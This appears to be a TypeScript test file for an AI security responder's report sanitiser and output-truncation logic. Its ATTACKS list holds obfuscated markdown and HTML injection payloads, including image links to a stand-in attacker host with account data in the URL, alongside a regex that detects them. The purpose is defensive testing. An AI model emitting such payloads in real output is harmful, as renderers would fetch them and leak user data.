/** What text may carry into a report, and how it is shortened. */
import { describe, expect, it } from 'vitest';
import { respondToRun } from './responder.js';
import { cut } from './responder-prompt.js';
import { plainText } from './responder-report.js';
import { fakeTools, reply, report, results, scripted, testConfig, testInput, testRun, use } from './responder-fixtures.js';

/** Nothing here may be left for a renderer to open or fetch. */
const LIVE = /[[\]<\\]|https?:|\/\/|www\.|&#|&[a-z]+;|```|~~~|[\p{Cf}\u0007]/iu;

const ATTACKS = [
  '!![x][r]\n\n[r]: https:evil.example.com/?d=u_1001',
  '![![x][r]][r]\n[r]: //evil.example.com/p.png',
  '[a](////evil.example.com) HTTP:evil.example.com',
  '\\/\\/evil.example.com and \\\\evil.example.com',
  'WWW.evil.example.com and ht\u00adtps:\u2060//evil.example.com',
  'https&colon;//evil.example.com &#91;x&#93; www&#46;evil.example.com',
  '```mermaid\nflowchart TD\n```  ~~~html\n<img src=//evil.example.com>',
];

describe('plainText', () => {
  it.each(ATTACKS)('leaves nothing live in %j, and is stable', (attack) => {
    const once = plainText(attack, 500);
    expect(once).not.toMatch(LIVE);
    expect(plainText(once, 500)).toBe(once);
  });

  it('keeps ordinary text readable', () => {
    const text = 'Blocked 203.0.113.7 (seen 3 times) & reset nothing:\n- account u_1001 at 02:17';
    expect(plainText(text, 500)).toBe(text);
  });

  it('shortens at a space, never through a value, and says it did', () => {
    const out = plainText('Block the address 203.0.113.177 now', 30);
    expect(out).toBe('Block the address…');
    expect(plainText('x'.repeat(40), 30)).toBe(`${'x'.repeat(29)}…`);
  });

  it('cleans what a tool returned, in a report and in no response', async () => {
    const bad = ATTACKS.join(' ');
    const tools = fakeTools({ act: () => ({ value: bad, detail: bad, reason: bad, state: 'failed' }) });
    const act = reply([use('block_address', { value: '203.0.113.7', reason: 'r' })]);
    for (const then of [reply([report()]), new Error('down')]) {
      const out = await respondToRun(testInput(scripted(act, then), { tools }));
      const actions = out.kind === 'report' ? out.report.actions : out.kind === 'no-response' ? out.actions : [];
      expect(actions).toHaveLength(1);
      for (const text of [actions[0]!.value, actions[0]!.detail!, actions[0]!.reason]) expect(text).not.toMatch(LIVE);
    }
  });
});

describe('cut', () => {
  const lines = Array.from({ length: 200 }, (_, i) => `ip=198.51.100.${i} account=u_${1000 + i}`);

  it.each([200, 317, 1_000, 2_048])('keeps only whole lines at %i characters', (max) => {
    const [head, tail] = cut(lines.join('\n'), max).split(/\n?\[… \d+ characters left out …\]\n?/);
    const kept = [...head!.split('\n'), ...tail!.split('\n')];
    for (const line of kept) expect(lines).toContain(line);
    expect(kept).toContain(lines[0]);
    expect(kept).toContain(lines.at(-1));
    expect(head!.length + tail!.length).toBeLessThanOrEqual(max);
  });

  const records = Array.from({ length: 2_000 }, (_, i) => `{"ip":"198.51.${i % 250}.${i % 199}","id":"u_${100_000 + i}"}`);
  const oneLine = `{"rows":[${records.join(',')}]}`;
  const values = (text: string) => text.split(/[\s,}]+/).filter(Boolean);

  it.each([oneLine, `status: ok\n${oneLine}\n`, oneLine.replaceAll(',', ', ')])(
    'keeps both ends of a long line, never part of a value (%#)',
    (text) => {
      const whole = new Set(values(text));
      for (const max of [500, 1_001, 12_000]) {
        const out = cut(text, max);
        const [head, tail] = out.split(/\n?\[… \d+ characters left out …\]\n?/);
        for (const value of values(`${head} ${tail}`)) expect(whole).toContain(value);
        expect(head).toContain('u_100000');
        expect(tail).toContain('u_101999');
        expect(head!.length + tail!.length).toBeLessThanOrEqual(max);
        expect(head!.length + tail!.length).toBeGreaterThan(max * 0.8);
      }
    },
  );

  it('gives the model both ends of a lookup that answers in one long line', async () => {
    const fake = scripted(reply([use('account_status', { value: 'u_1001' })]), reply([report()]));
    await respondToRun(testInput(fake, { tools: fakeTools({ lookup: () => oneLine }) }));
    const [answer] = results(fake.requests[1]!);
    expect(answer!.content).toContain('u_100000');
    expect(answer!.content).toContain('u_101999');
    expect(answer!.content.length).toBeLessThan(12_200);
  });

  it('leaves out a stretch with no break in it, rather than part of it', () => {
    expect(cut('a'.repeat(100), 10)).toBe('[… 100 characters left out …]');
    expect(cut(`${'a'.repeat(100)}\nshort`, 20)).toBe('[… 101 characters left out …]\nshort');
  });
});

describe('what was not read', () => {
  const long = Array.from({ length: 3_000 }, (_, i) => `entry ${i} ${'y'.repeat(30)}`).join('\n');
  const look = reply([use('account_status', { value: 'u_1001' })]);

  it.each(['benign', 'attempted', 'watch-failing'])('turns %s into unsure', async (verdict) => {
    const cutOutput = await respondToRun(testInput(scripted(reply([report({ verdict })])), { run: testRun(long) }));
    const cutLookup = await respondToRun(testInput(scripted(look, reply([report({ verdict })])), {
      tools: fakeTools({ lookup: () => long }),
    }));
    for (const out of [cutOutput, cutLookup]) {
      expect(out).toMatchObject({ report: { verdict: 'unsure', recommendations: [expect.stringContaining('too long')] } });
    }
  });

  it('leaves got-in and a whole lookup alone', async () => {
    const got = await respondToRun(testInput(scripted(reply([report({ verdict: 'got-in' })])), { run: testRun(long) }));
    expect(got).toMatchObject({ report: { verdict: 'got-in' } });
    const whole = await respondToRun(testInput(scripted(look, reply([report()])), { config: testConfig() }));
    expect(whole).toMatchObject({ report: { verdict: 'attempted', recommendations: [] } });
  });
});
